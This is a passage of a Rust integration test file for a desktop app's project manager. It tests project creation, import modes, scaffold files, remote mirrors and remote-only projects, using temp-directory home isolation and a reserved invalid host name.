use std::env;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::{Mutex, OnceLock};

use app_lib::commands::project_transfer::{
    export_project_blocking, import_project_export_blocking, inspect_project_export_blocking,
    preview_project_export_blocking, ExportProjectRequest, ImportBundleRequest, MirrorSource,
};
use app_lib::commands::projects::{
    add_compute_host, archive_project_blocking, clear_archive, create_project_blocking, delete_archived_project_blocking, get_projects,
    delete_due_archived_project_blocking, import_project_blocking, keep_archived_project_blocking, list_archived_projects, load_project_blocking,
    restore_archived_project_blocking, save_projects,
    set_project_auto_connect, set_project_description, set_project_git_push_mcp, set_project_remote_control,
    set_project_schedule_mcp,
    set_project_git_disabled_blocking, set_project_sandbox_blocking, set_project_sandbox_spec, CreateProjectRequest, ImportProjectRequest,
    GITIGNORE_DEFAULT,
};
use app_lib::schema::project::{
    ComputeHost, RemoteSpec, SandboxScope, SandboxSourceDecision, SandboxSpec, SandboxToggleOutcome,
};
use tempfile::{Builder, TempDir};

/// The backend's own default scaffold plus the `.gitignore` `scaffold_project`
/// writes separately. Derived from the catalog rather than copied, so a change
/// to a scaffold template can't leave these assertions asserting text nothing
/// writes any more.
fn scaffolds() -> Vec<(&'static str, &'static str)> {
    let mut v: Vec<(&str, &str)> = app_lib::services::scaffold::defaults()
        .map(|doc| (doc.name, doc.template))
        .collect();
    v.push((".gitignore", GITIGNORE_DEFAULT));
    v
}

fn repo_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .expect("src-tauri has parent")
        .to_path_buf()
}

fn test_projects_root() -> PathBuf {
    repo_root().join("test_projects")
}

fn test_lock() -> &'static Mutex<()> {
    static LOCK: OnceLock<Mutex<()>> = OnceLock::new();
    LOCK.get_or_init(|| Mutex::new(()))
}

/// Every env var the backend resolves user-state locations from. `HOME` feeds
/// `paths::home_dir`/`storage::state_dir` on Unix; on Windows `home_dir` reads
/// `USERPROFILE` (then `HOMEDRIVE`/`HOMEPATH`) and `state_dir` reads `APPDATA` —
/// overriding only `HOME` there sent every test write into the REAL
/// `~\tabtivity\projects` and `%APPDATA%\tabtivity\projects.json` (junk projects in
/// the user's live store). All of them must point into the temp home.
const HOME_ENV_KEYS: &[&str] = &["HOME", "USERPROFILE", "HOMEDRIVE", "HOMEPATH", "APPDATA"];

struct HomeGuard {
    old: Vec<(&'static str, Option<std::ffi::OsString>)>,
}

impl HomeGuard {
    fn set(home: &Path) -> Self {
        // Env is mutated only while holding the test lock.
        let old = HOME_ENV_KEYS
            .iter()
            .map(|&key| (key, env::var_os(key)))
            .collect();
        unsafe {
            env::set_var("HOME", home);
            env::set_var("USERPROFILE", home);
            // Neutralize the HOMEDRIVE/HOMEPATH fallback rather than try to
            // split a temp path into drive+path.
            env::remove_var("HOMEDRIVE");
            env::remove_var("HOMEPATH");
            env::set_var("APPDATA", home.join("AppData").join("Roaming"));
        }
        Self { old }
    }
}

impl Drop for HomeGuard {
    fn drop(&mut self) {
        // Restore the caller's env as soon as the scoped test ends.
        unsafe {
            for (key, value) in &self.old {
                match value {
                    Some(v) => env::set_var(key, v),
                    None => env::remove_var(key),
                }
            }
        }
    }
}

fn with_isolated_home<T>(prefix: &str, f: impl FnOnce(&Path) -> T) -> T {
    let _guard = test_lock().lock().expect("test lock");
    let base = test_projects_root();
    fs::create_dir_all(&base).expect("create test_projects root");

    let home = Builder::new()
        .prefix(prefix)
        .tempdir_in(&base)
        .expect("tempdir in test_projects");
    let _home_guard = HomeGuard::set(home.path());

    f(home.path())
}

fn tempdir_in_test_projects(prefix: &str) -> TempDir {
    let base = test_projects_root();
    fs::create_dir_all(&base).expect("create test_projects root");
    Builder::new()
        .prefix(prefix)
        .tempdir_in(&base)
        .expect("tempdir in test_projects")
}

fn write_scaffold(dir: &Path, name: &str, content: &str) {
    let path = dir.join(name);
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).expect("create scaffold parent");
    }
    fs::write(path, content).expect("write scaffold");
}

fn seed_project(dir: &Path, tag: &str) {
    fs::create_dir_all(dir).expect("create project dir");
    write_scaffold(dir, "AGENTS.md", &format!("{tag}:agents\n"));
    write_scaffold(dir, "TODO.md", &format!("{tag}:todo\n"));
    write_scaffold(dir, ".gitignore", &format!("{tag}:gitignore\n"));
    write_scaffold(
        dir,
        ".claude/settings.json",
        &format!(r#"{{"marker":"{tag}"}}"#),
    );
    fs::write(dir.join("notes.txt"), format!("{tag}:notes\n")).expect("write notes");
    fs::create_dir_all(dir.join("nested")).expect("create nested dir");
    fs::write(dir.join("nested/info.txt"), format!("{tag}:nested\n")).expect("write nested file");
}

fn assert_scaffold_state(dir: &Path, tag: &str) {
    for (name, default_content) in scaffolds() {
        let path = dir.join(name);
        assert!(path.exists(), "missing scaffold: {name}");
        let actual = fs::read_to_string(&path).expect("read scaffold");
        let expected = match name {
            "AGENTS.md" => format!("{tag}:agents\n"),
            ".gitignore" => format!("{tag}:gitignore\n"),
            _ => default_content.to_string(),
        };
        assert_eq!(actual, expected, "unexpected contents for {name}");
    }
    // Files the seed holds that are not in the default set are the user's:
    // kept byte for byte, and nothing outside the lean set is added.
    assert_eq!(fs::read_to_string(dir.join("TODO.md")).unwrap(), format!("{tag}:todo\n"));
    assert_eq!(
        fs::read_to_string(dir.join(".claude/settings.json")).unwrap(),
        format!(r#"{{"marker":"{tag}"}}"#)
    );
    for name in ["CLAUDE.md", "GEMINI.md", "PROJECT.md", "ROADMAP.md", "STATUS.md", "DOCUMENTATION.md", "REMARKS.md"] {
        assert!(!dir.join(name).exists(), "{name} is not scaffolded any more");
    }
}

fn assert_project_registered(expected_local_file: &Path, expected_name: &str) {
    let projects = get_projects().expect("get projects");
    let entry = projects
        .iter()
        .find(|p| Path::new(&p.local_file) == expected_local_file)
        .unwrap_or_else(|| panic!("project not registered: {}", expected_local_file.display()));
    assert_eq!(entry.name, expected_name);
    assert_eq!(entry.status, "inactive");
}

#[test]
fn corrupt_projects_registry_is_never_replaced_with_a_default() {
    with_isolated_home("corrupt-registry-home", |_| {
        let path = app_lib::storage::state_dir().join("projects.json");
        fs::create_dir_all(path.parent().unwrap()).expect("state dir");
        fs::write(&path, b"{broken").expect("corrupt registry fixture");

        assert!(save_projects(Vec::new()).is_err());
        assert_eq!(fs::read(path).unwrap(), b"{broken");
    });
}

#[test]
fn stale_frontend_save_preserves_a_newer_entry_patch() {
    with_isolated_home("stale-save-home", |_| {
        let target = tempdir_in_test_projects("stale-save-target");
        let entry = create_project_blocking(CreateProjectRequest {
            name: "stale-save".to_string(),
            directory: target.path().join("project").to_string_lossy().to_string(),
            description: None,
            git_type: None,
            git_provider: None,
            skip_scaffold: false,
            remote: None,
            remote_only: false,
            mirror_parent: None,
            vm: None,
        })
        .expect("create project");
        let mut stale = get_projects().expect("load stale snapshot");

        set_project_description(entry.id.clone(), Some("newer".to_string()))
            .expect("patch description");
        stale
            .iter_mut()
            .find(|project| project.id == entry.id)
            .expect("stale entry")
            .status = "active".to_string();
        save_projects(stale).expect("save stale frontend snapshot");

        let current = get_projects().expect("reload registry");
        let current = current
            .iter()
            .find(|project| project.id == entry.id)
            .expect("current entry");
        assert_eq!(current.status, "active");
        assert_eq!(
            current
                .extra
                .get("description")
                .and_then(|value| value.as_str()),
            Some("newer")
        );
    });
}

/// A new project never moves into a folder that is already there: the files
/// stay byte-for-byte, no `project.json` is written, nothing is registered.
/// (Importing is the verb for an existing folder — see the import tests below.)
#[test]
fn create_project_refuses_an_existing_folder() {
    with_isolated_home("create-home", |_| {
        let target = tempdir_in_test_projects("create-target");
        seed_project(target.path(), "create");

        let req = CreateProjectRequest {
            name: "create-project".to_string(),
            directory: target.path().to_string_lossy().to_string(),
            description: Some("Create description".to_string()),
            git_type: None,
            git_provider: None,
            skip_scaffold: false,
            remote: None,
            remote_only: false,
            mirror_parent: None,
            vm: None,
        };

        let err = create_project_blocking(req).expect_err("an existing folder is refused");
        assert!(err.contains("already exists"), "{err}");

        assert_eq!(fs::read_to_string(target.path().join("AGENTS.md")).unwrap(), "create:agents\n");
        assert_eq!(fs::read_to_string(target.path().join("TODO.md")).unwrap(), "create:todo\n");
        assert_eq!(fs::read_to_string(target.path().join(".gitignore")).unwrap(), "create:gitignore\n");
        assert_eq!(
            fs::read_to_string(target.path().join(".claude/settings.json")).unwrap(),
            r#"{"marker":"create"}"#
        );
        assert!(!target.path().join("CLAUDE.md").exists(), "nothing scaffolded");
        assert!(!target.path().join("project.json").exists());
        assert!(!target.path().join(".git").exists());
        assert!(get_projects().expect("get projects").is_empty());
    });
}

/// The same refusal for an existing folder that holds nothing at all — and a
/// fresh one next to it is created and scaffolded as usual.
#[test]
fn create_project_refuses_an_existing_empty_folder_but_creates_a_fresh_one() {
    with_isolated_home("create-empty-home", |_| {
        let target = tempdir_in_test_projects("create-empty-target");
        let req = |dir: &Path| CreateProjectRequest {
            name: "create-project".to_string(),
            directory: dir.to_string_lossy().to_string(),
            description: None,
            git_type: Some("none".to_string()),
            git_provider: None,
            skip_scaffold: false,
            remote: None,
            remote_only: false,
            mirror_parent: None,
            vm: None,
        };

        assert!(create_project_blocking(req(target.path())).is_err());
        assert_eq!(fs::read_dir(target.path()).unwrap().count(), 0);

        let fresh = target.path().join("fresh");
        let entry = create_project_blocking(req(&fresh)).expect("create into a new folder");
        assert_eq!(entry.local_file, fresh.join("project.json").to_string_lossy());
        assert!(fresh.join("AGENTS.md").is_file());
        assert_project_registered(&fresh.join("project.json"), "create-project");
    });
}

/// A new **git-backed** remote project starts with lockstep ON, so the git-tracked
/// tree is kept in step semantically (commits/refs) from the first launch instead
/// of waiting for the user to find the toggle. This is the same default
/// `extend_project_to_remote` applies, and it is safe for the same reason: the host
/// root was just created empty, so the first pass can only seed one direction.
///
/// The companion half of the default is that byte-sync stays opt-in per path (no
/// marker ⇒ `is_auto` false), which is what leaves gitignored host-side data — the
/// experiment output a remote project exists to produce — where it is.
#[test]
fn create_remote_project_enables_lockstep_when_git_backed() {
    with_isolated_home("remote-lockstep-home", |_| {
        let mirror_parent = tempdir_in_test_projects("remote-ls-mirror");
        let req = CreateProjectRequest {
            name: "remote-git-project".to_string(),
            directory: String::new(),
            description: None,
            git_type: Some("local".to_string()),
            git_provider: None,
            skip_scaffold: false,
            remote: Some(RemoteSpec {
                user: Some("alice".to_string()),
                host: "nonexistent.invalid".to_string(),
                port: None,
                remote_path: "/home/alice/work".to_string(),
                openvpn: None,
                auto_connect: None,
                key_auth: None,
                persist_sessions: None,
                agent_dir: None,
                vm: None,
                remote_only: None,
                label: None,
                extra: Default::default(),
            }),
            remote_only: false,
            mirror_parent: Some(mirror_parent.path().to_string_lossy().to_string()),
            vm: None,
        };

        let entry = create_project_blocking(req).expect("create remote git project");
        let state = app_lib::services::git_peer::load_state(&entry.id);
        assert!(
            state.enabled,
            "a git-backed remote project should start with lockstep enabled"
        );
    });
}

/// The gate is the mirror actually being a repo, not the `git_type` tag: a
/// `none` project has no history to seed a pairing from, so lockstep stays off
/// (its default) rather than being enabled over an empty non-repo.
#[test]
fn create_remote_project_leaves_lockstep_off_without_git() {
    with_isolated_home("remote-nolockstep-home", |_| {
        let mirror_parent = tempdir_in_test_projects("remote-nols-mirror");
        let req = CreateProjectRequest {
            name: "remote-plain-project".to_string(),
            directory: String::new(),
            description: None,
            git_type: Some("none".to_string()),
            git_provider: None,
            skip_scaffold: false,
            remote: Some(RemoteSpec {
                user: Some("alice".to_string()),
                host: "nonexistent.invalid".to_string(),
                port: None,
                remote_path: "/home/alice/work".to_string(),
                openvpn: None,
                auto_connect: None,
                key_auth: None,
                persist_sessions: None,
                agent_dir: None,
                vm: None,
                remote_only: None,
                label: None,
                extra: Default::default(),
            }),
            remote_only: false,
            mirror_parent: Some(mirror_parent.path().to_string_lossy().to_string()),
            vm: None,
        };

        let entry = create_project_blocking(req).expect("create remote non-git project");
        let state = app_lib::services::git_peer::load_state(&entry.id);
        assert!(
            !state.enabled,
            "a non-git remote project has nothing to keep in step; lockstep stays off"
        );
    });
}

#[test]
fn create_remote_project_scaffolds_the_local_mirror() {
    with_isolated_home("remote-home", |_| {
        // Where the local mirror twin (working copy) should land. The host is a
        // reserved `.invalid` name so the best-effort remote `mkdir -p` fails fast
        // (NXDOMAIN) without touching the network — scaffolding the mirror must
        // happen regardless, since bytes only reach the host on a manual push.
        let mirror_parent = tempdir_in_test_projects("remote-mirror");

        let req = CreateProjectRequest {
            name: "remote-project".to_string(),
            directory: String::new(),
            description: Some("Remote description".to_string()),
            git_type: Some("none".to_string()),
            git_provider: None,
            skip_scaffold: false,
            remote: Some(RemoteSpec {
                user: Some("alice".to_string()),
                host: "nonexistent.invalid".to_string(),
                port: None,
                remote_path: "/home/alice/work".to_string(),
                openvpn: None,
                auto_connect: None,
                key_auth: None,
                persist_sessions: None,
                agent_dir: None,
                vm: None,
                remote_only: None,
                label: None,
                extra: Default::default(),
            }),
            remote_only: false,
            mirror_parent: Some(mirror_parent.path().to_string_lossy().to_string()),
            vm: None,
        };

        let entry = create_project_blocking(req).expect("create remote project");
        assert!(
            entry.extra.contains_key("remote"),
            "entry should carry a remote spec"
        );

        // The scaffold lives in the local mirror, not the (project.json-only)
        // state directory the entry's local_file points at.
        let mirror = entry
            .extra
            .get("mirror")
            .and_then(|v| v.as_str())
            .expect("remote entry carries a mirror path");
        let mirror_dir = Path::new(mirror);
        for (name, default_content) in scaffolds() {
            // `.gitignore` is a git-axis artifact: a `git_type: "none"` project
            // never gets one written, so it must be absent from the mirror.
            if name == ".gitignore" {
                assert!(
                    !mirror_dir.join(name).exists(),
                    "git_type none must not scaffold a .gitignore"
                );
                continue;
            }
            let path = mirror_dir.join(name);
            assert!(path.exists(), "missing mirror scaffold: {name}");
            let actual = fs::read_to_string(&path).expect("read mirror scaffold");
            assert_eq!(actual, default_content, "unexpected contents for {name}");
        }

        // git_type "none" means no repo was initialized in the mirror.
        assert!(
            !mirror_dir.join(".git").exists(),
            "git_type none must not init a mirror repo"
        );

        assert_project_registered(&PathBuf::from(&entry.local_file), "remote-project");
    });
}

/// The posture is the backend's to write: a `remote_only` the renderer puts
/// inside `req.remote` (create) or a worker's spec (add machine) never reaches
/// `projects.json` or `project.json`, so the project stays a plain Remote with
/// its local copy. `mirror_dir_opt` answers by id like `local_copy_in`: the
/// mirror for it, `None` for a local project and an unknown id.
#[test]
fn a_renderer_sent_remote_only_is_never_stored() {
    with_isolated_home("remote-only-strip-home", |_| {
        let mirror_parent = tempdir_in_test_projects("remote-only-strip-mirror");
        let entry = create_project_blocking(CreateProjectRequest {
            name: "strip-project".to_string(),
            directory: String::new(),
            description: None,
            git_type: Some("none".to_string()),
            git_provider: None,
            skip_scaffold: true,
            remote: Some(RemoteSpec {
                user: Some("alice".to_string()),
                host: "nonexistent.invalid".to_string(),
                port: None,
                remote_path: "/home/alice/work".to_string(),
                openvpn: None,
                auto_connect: None,
                key_auth: None,
                persist_sessions: None,
                agent_dir: None,
                vm: None,
                remote_only: Some(true),
                label: None,
                extra: Default::default(),
            }),
            remote_only: false,
            mirror_parent: Some(mirror_parent.path().to_string_lossy().to_string()),
            vm: None,
        })
        .expect("create remote project");
        let stored = || {
            get_projects()
                .expect("get projects")
                .into_iter()
                .find(|p| p.id == entry.id)
                .expect("registered")
        };
        let remote = stored().extra.get("remote").cloned().expect("a remote spec");
        assert!(remote.get("remote_only").is_none(), "projects.json: {remote}");
        let display = fs::read_to_string(&entry.local_file).expect("project.json");
        assert!(!display.contains("remote_only"), "project.json: {display}");

        let mirror = stored().extra.get("mirror").and_then(|v| v.as_str()).map(PathBuf::from);
        assert!(mirror.is_some(), "a plain Remote keeps its mirror");
        assert_eq!(app_lib::services::remote_sync::mirror_dir_opt(&entry.id), mirror);

        let worker: ComputeHost = serde_json::from_value(serde_json::json!({
            "id": "w1", "host": "gpu.invalid", "remote_path": "/srv/p", "remote_only": true,
        }))
        .unwrap();
        assert_eq!(worker.spec.remote_only, Some(true));
        let hosts = add_compute_host(entry.id.clone(), worker).expect("add worker");
        assert_eq!(hosts[0].spec.remote_only, None);
        let workers = stored().extra.get("compute_hosts").cloned().expect("stored workers");
        assert!(workers[0].get("remote_only").is_none(), "compute_hosts: {workers}");
        let display = fs::read_to_string(&entry.local_file).expect("project.json");
        assert!(!display.contains("remote_only"), "project.json: {display}");

        let target = tempdir_in_test_projects("remote-only-strip-local");
        let local = new_local_project("strip-local", target.path());
        assert_eq!(app_lib::services::remote_sync::mirror_dir_opt(&local.id), None);
        assert_eq!(app_lib::services::remote_sync::mirror_dir_opt("no-such-project"), None);
    });
}

fn remote_only_spec(remote_path: &str) -> RemoteSpec {
    RemoteSpec {
        user: Some("alice".to_string()),
        host: "nonexistent.invalid".to_string(),
        port: None,
        remote_path: remote_path.to_string(),
        openvpn: None,
        auto_connect: None,
        key_auth: None,
        persist_sessions: None,
        agent_dir: None,
        vm: None,
        remote_only: None,
        label: None,
        extra: Default::default(),
    }
}

/// A remote-only creation or import (the request's top-level `remoteOnly`)
/// stores `remote_only: true` in both copies and keeps nothing local but
/// `project.json`: no `extra["mirror"]`, no mirror folder under the chosen
/// parent or the default one, no scaffold, no lockstep state. A git-backed
/// create keeps its label (the repo is made on the host later by
/// `remote_project_init_host`).
#[test]
fn a_remote_only_project_keeps_nothing_local() {
    with_isolated_home("remote-only-create-home", |_| {
        let mirror_parent = tempdir_in_test_projects("remote-only-create-mirror");
        let entry = create_project_blocking(CreateProjectRequest {
            name: "host-only".to_string(),
            directory: String::new(),
            description: None,
            git_type: Some("local".to_string()),
            git_provider: None,
            skip_scaffold: false,
            remote: Some(remote_only_spec("/home/alice/host-only")),
            remote_only: true,
            mirror_parent: Some(mirror_parent.path().to_string_lossy().to_string()),
            vm: None,
        })
        .expect("create remote-only project");
        let stored = get_projects()
            .expect("get projects")
            .into_iter()
            .find(|p| p.id == entry.id)
            .expect("registered");
        let remote = stored.extra.get("remote").cloned().expect("a remote spec");
        assert_eq!(remote.get("remote_only"), Some(&serde_json::json!(true)), "projects.json: {remote}");
        assert!(!stored.extra.contains_key("mirror"), "no mirror recorded");
        assert_eq!(stored.extra.get("git_type").and_then(|v| v.as_str()), Some("local"));
        let display: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(&entry.local_file).expect("project.json")).unwrap();
        assert_eq!(display["remote"]["remote_only"], serde_json::json!(true), "project.json: {display}");
        assert!(display.get("mirror").is_none_or(|m| m.is_null()), "project.json: {display}");

        let state_dir = PathBuf::from(&entry.local_file).parent().expect("state dir").to_path_buf();
        let names: Vec<String> = fs::read_dir(&state_dir)
            .expect("state dir")
            .map(|e| e.unwrap().file_name().to_string_lossy().to_string())
            .collect();
        assert_eq!(names, vec!["project.json".to_string()], "no mirror, scaffold or lockstep state");
        assert_eq!(fs::read_dir(mirror_parent.path()).expect("parent").count(), 0, "no mirror under the parent");
        assert_eq!(app_lib::services::remote_sync::mirror_dir_opt(&entry.id), None);

        let imported = import_project_blocking(ImportProjectRequest {
            source_dir: String::new(),
            name: "host-only-import".to_string(),
            description: None,
            git_type: Some("none".to_string()),
            git_provider: None,
            mode: "keep".to_string(),
            scaffold_fill_modes: None,
            manual_validation_confirmed: None,
            skip_scaffold: false,
            remote: Some(remote_only_spec("/home/alice/existing")),
            remote_only: true,
            mirror_parent: Some(mirror_parent.path().to_string_lossy().to_string()),
        })
        .expect("import remote-only project");
        let stored = get_projects()
            .expect("get projects")
            .into_iter()
            .find(|p| p.id == imported.id)
            .expect("registered");
        assert_eq!(stored.extra["remote"]["remote_only"], serde_json::json!(true));
        assert!(!stored.extra.contains_key("mirror"), "no mirror recorded");
        assert_eq!(fs::read_dir(mirror_parent.path()).expect("parent").count(), 0, "no mirror under the parent");
        assert_eq!(app_lib::services::remote_sync::mirror_dir_opt(&imported.id), None);
    });
}

/// Rewrite one registry entry in `projects.json` directly (the test needs
/// shapes no command writes on purpose: a default-location mirror, a stale
/// `"local"` run host).
fn edit_registry_entry(id: &str, edit: impl FnOnce(&mut serde_json::Map<String, serde_json::Value>)) {
    let path = app_lib::storage::projects_path();
    let mut list: serde_json::Value = serde_json::from_str(&fs::read_to_string(&path).expect("projects.json")).unwrap();
    let entry = list
        .as_array_mut()
        .expect("a list")
        .iter_mut()
        .find(|e| e["id"] == serde_json::json!(id))
        .expect("entry")
        .as_object_mut()
        .unwrap();
    edit(entry);
    fs::write(&path, serde_json::to_string_pretty(&list).unwrap()).unwrap();
}

/// E8: a plain Remote project whose mirror sits at the default location
/// inside the state dir stops keeping it. The registry and `project.json` read
/// remote-only, `mirror` and the `"local"` run host are gone, `sync.json` and
/// `git_peer.json` are cleared while `local_loss.json` survives, and the folder
/// — `.git` included — is moved out to the projects-ssh root as
/// `<name> (local copy)`, never deleted. Then the reverse: without
/// `keepLocalCopy` a remote-only project is refused; with it the mirror is
/// recorded and `remote_only` removed in both copies.
#[test]
fn a_remote_project_stops_and_resumes_keeping_a_local_copy() {
    use app_lib::commands::remote_unpair::{apply_unpair_blocking, move_out_blocking};
    with_isolated_home("unpair-home", |_| {
        let mirror_parent = tempdir_in_test_projects("unpair-mirror");
        let entry = create_project_blocking(CreateProjectRequest {
            name: "Paired".to_string(),
            directory: String::new(),
            description: None,
            git_type: Some("none".to_string()),
            git_provider: None,
            skip_scaffold: true,
            remote: Some(remote_only_spec("/home/alice/paired")),
            remote_only: false,
            mirror_parent: Some(mirror_parent.path().to_string_lossy().to_string()),
            vm: None,
        })
        .expect("create remote project");
        let id = entry.id.clone();
        // The old default location, as a project from before configurable
        // mirrors has it.
        edit_registry_entry(&id, |e| {
            e.remove("mirror");
            e.insert("run_host".into(), serde_json::json!("local"));
        });
        let default_mirror = app_lib::services::remote_sync::mirror_dir(&id);
        assert!(default_mirror.starts_with(app_lib::storage::state_dir()), "{}", default_mirror.display());
        fs::create_dir_all(default_mirror.join(".git")).unwrap();
        fs::write(default_mirror.join(".git").join("HEAD"), "ref: refs/heads/main\n").unwrap();
        fs::write(default_mirror.join("notes.txt"), "only here").unwrap();
        let manifest = app_lib::services::remote_sync::manifest_path(&id);
        let peer_state = app_lib::services::git_peer::state_path(&id);
        let loss = app_lib::services::local_loss::log_path(&id);
        for f in [&manifest, &peer_state, &loss] {
            fs::create_dir_all(f.parent().unwrap()).unwrap();
            fs::write(f, "{}").unwrap();
        }

        // A mirror that is not the one the preview saw is refused.
        let elsewhere = mirror_parent.path().join("elsewhere");
        let err = apply_unpair_blocking(&id, &elsewhere).err().expect("refused");
        assert!(err.contains("_MIRROR_CHANGED:"), "{err}");

        let plan = apply_unpair_blocking(&id, &default_mirror).expect("unpair");
        let outcome = move_out_blocking(plan);
        assert!(outcome.moved, "{:?}", outcome.move_error);
        let kept = PathBuf::from(&outcome.kept_at);
        assert_eq!(kept.parent(), Some(app_lib::paths::projects_ssh_root().as_path()));
        assert!(kept.file_name().unwrap().to_string_lossy().ends_with(" (local copy)"), "{}", kept.display());
        assert_eq!(fs::read_to_string(kept.join("notes.txt")).unwrap(), "only here");
        assert!(kept.join(".git").join("HEAD").is_file());
        assert!(!default_mirror.exists(), "nothing left where mirror_dir would find it");
        assert!(!manifest.exists() && !peer_state.exists(), "host-bound state cleared");
        assert!(loss.exists(), "local_loss.json survives");

        let stored = get_projects().unwrap().into_iter().find(|p| p.id == id).unwrap();
        assert_eq!(stored.extra["remote"]["remote_only"], serde_json::json!(true));
        assert_eq!(stored.extra["remote"]["host"], serde_json::json!("nonexistent.invalid"), "the spec is kept");
        assert!(!stored.extra.contains_key("mirror") && !stored.extra.contains_key("run_host"));
        let display: serde_json::Value = serde_json::from_str(&fs::read_to_string(&stored.local_file).unwrap()).unwrap();
        assert_eq!(display["remote"]["remote_only"], serde_json::json!(true), "{display}");
        assert!(display.get("mirror").is_none_or(|m| m.is_null()), "{display}");
        assert_eq!(app_lib::services::remote_sync::mirror_dir_opt(&id), None);
        // A second conversion is refused.
        assert!(apply_unpair_blocking(&id, &default_mirror).is_err());

        // The reverse.
        use app_lib::commands::projects::set_remote_mirror_dir_blocking;
        let target = mirror_parent.path().join("back");
        let err = set_remote_mirror_dir_blocking(id.clone(), target.to_string_lossy().to_string(), false).unwrap_err();
        assert!(err.contains("_REMOTE_ONLY:"), "{err}");
        assert!(!target.exists(), "a refusal mints no folder");
        let inside = app_lib::storage::state_dir().join("x");
        assert!(set_remote_mirror_dir_blocking(id.clone(), inside.to_string_lossy().to_string(), true).is_err());
        let resolved = set_remote_mirror_dir_blocking(id.clone(), target.to_string_lossy().to_string(), true).expect("keep a local copy");
        assert!(target.is_dir());
        let stored = get_projects().unwrap().into_iter().find(|p| p.id == id).unwrap();
        assert!(stored.extra["remote"].get("remote_only").is_none(), "{}", stored.extra["remote"]);
        assert_eq!(stored.extra["mirror"], serde_json::json!(resolved));
        let display: serde_json::Value = serde_json::from_str(&fs::read_to_string(&stored.local_file).unwrap()).unwrap();
        assert!(display["remote"].get("remote_only").is_none_or(|v| v.is_null()), "{display}");
        assert_eq!(display["mirror"], serde_json::json!(resolved));
        assert_eq!(app_lib::services::remote_sync::mirror_dir_opt(&id), Some(target.clone()));
    });
}

/// An explicit-path mirror stays where it is on the conversion, now a plain
/// folder the project no longer names.
#[test]
fn an_explicit_mirror_stays_in_place_when_the_copy_is_dropped() {
    use app_lib::commands::remote_unpair::{apply_unpair_blocking, move_out_blocking};
    with_isolated_home("unpair-explicit-home", |_| {
        let mirror_parent = tempdir_in_test_projects("unpair-explicit-mirror");
        let entry = create_project_blocking(CreateProjectRequest {
            name: "Explicit".to_string(),
            directory: String::new(),
            description: None,
            git_type: Some("none".to_string()),
            git_provider: None,
            skip_scaffold: true,
            remote: Some(remote_only_spec("/home/alice/explicit")),
            remote_only: false,
            mirror_parent: Some(mirror_parent.path().to_string_lossy().to_string()),
            vm: None,
        })
        .expect("create remote project");
        let mirror = app_lib::services::remote_sync::mirror_dir(&entry.id);
        assert!(mirror.starts_with(mirror_parent.path()));
        fs::create_dir_all(&mirror).unwrap();
        fs::write(mirror.join("keep.txt"), "x").unwrap();
        let outcome = move_out_blocking(apply_unpair_blocking(&entry.id, &mirror).expect("unpair"));
        assert!(!outcome.moved && outcome.move_error.is_none());
        assert_eq!(PathBuf::from(&outcome.kept_at), mirror);
        assert_eq!(fs::read_to_string(mirror.join("keep.txt")).unwrap(), "x");
    });
}

#[test]
fn import_project_copy_creates_missing_scaffolds_without_overwriting_existing_ones() {
    with_isolated_home("copy-home", |_| {
        let source = tempdir_in_test_projects("copy-source");
        seed_project(source.path(), "copy");

        let req = ImportProjectRequest {
            source_dir: source.path().to_string_lossy().to_string(),
            name: "copy-project".to_string(),
            description: Some("Copy description".to_string()),
            git_type: None,
            git_provider: None,
            mode: "copy".to_string(),
            scaffold_fill_modes: None,
            manual_validation_confirmed: Some(true),
            skip_scaffold: false,
            remote: None,
            remote_only: false,
            mirror_parent: None,
        };

        let entry = import_project_blocking(req).expect("import copy");
        let target = PathBuf::from(&entry.local_file)
            .parent()
            .expect("project file parent")
            .to_path_buf();

        assert_eq!(entry.name, "copy-project");
        assert_eq!(entry.status, "inactive");
        assert_eq!(
            entry.extra.get("description").and_then(|v| v.as_str()),
            Some("Copy description")
        );
        assert_eq!(
            entry.local_file,
            target.join("project.json").to_string_lossy()
        );
        assert!(source.path().exists(), "copy must keep the original source");
        assert!(
            source.path().join("notes.txt").exists(),
            "copy must keep source files"
        );

        assert_scaffold_state(&target, "copy");
        assert!(target.join("notes.txt").exists());
        assert!(target.join("nested/info.txt").exists());
        assert_project_registered(&target.join("project.json"), "copy-project");
    });
}

#[test]
fn import_project_move_creates_missing_scaffolds_without_overwriting_existing_ones() {
    with_isolated_home("move-home", |_| {
        let source = tempdir_in_test_projects("move-source");
        seed_project(source.path(), "move");

        let req = ImportProjectRequest {
            source_dir: source.path().to_string_lossy().to_string(),
            name: "move-project".to_string(),
            description: None,
            git_type: None,
            git_provider: None,
            mode: "move".to_string(),
            scaffold_fill_modes: None,
            manual_validation_confirmed: Some(true),
            skip_scaffold: false,
            remote: None,
            remote_only: false,
            mirror_parent: None,
        };

        let entry = import_project_blocking(req).expect("import move");
        let target = PathBuf::from(&entry.local_file)
            .parent()
            .expect("project file parent")
            .to_path_buf();

        assert_eq!(entry.name, "move-project");
        assert_eq!(entry.status, "inactive");
        assert_eq!(
            entry.local_file,
            target.join("project.json").to_string_lossy()
        );
        assert!(
            !source.path().exists(),
            "move must remove the original source"
        );

        assert_scaffold_state(&target, "move");
        assert!(target.join("notes.txt").exists());
        assert!(target.join("nested/info.txt").exists());
        assert_project_registered(&target.join("project.json"), "move-project");
    });
}

#[test]
fn import_project_keep_creates_missing_scaffolds_in_place_without_overwriting_existing_ones() {
    with_isolated_home("keep-home", |_| {
        let source = tempdir_in_test_projects("keep-source");
        seed_project(source.path(), "keep");

        let req = ImportProjectRequest {
            source_dir: source.path().to_string_lossy().to_string(),
            name: "keep-project".to_string(),
            description: Some("Keep description".to_string()),
            git_type: None,
            git_provider: None,
            mode: "keep".to_string(),
            scaffold_fill_modes: None,
            manual_validation_confirmed: None,
            skip_scaffold: false,
            remote: None,
            remote_only: false,
            mirror_parent: None,
        };

        let entry = import_project_blocking(req).expect("import keep");

        assert_eq!(entry.name, "keep-project");
        assert_eq!(entry.status, "inactive");
        assert_eq!(
            entry.extra.get("description").and_then(|v| v.as_str()),
            Some("Keep description")
        );
        assert_eq!(
            entry.local_file,
            source.path().join("project.json").to_string_lossy()
        );
        assert!(
            source.path().exists(),
            "keep must keep the source directory"
        );

        assert_scaffold_state(source.path(), "keep");
        assert!(source.path().join("notes.txt").exists());
        assert!(source.path().join("nested/info.txt").exists());
        assert_project_registered(&source.path().join("project.json"), "keep-project");
    });
}

#[test]
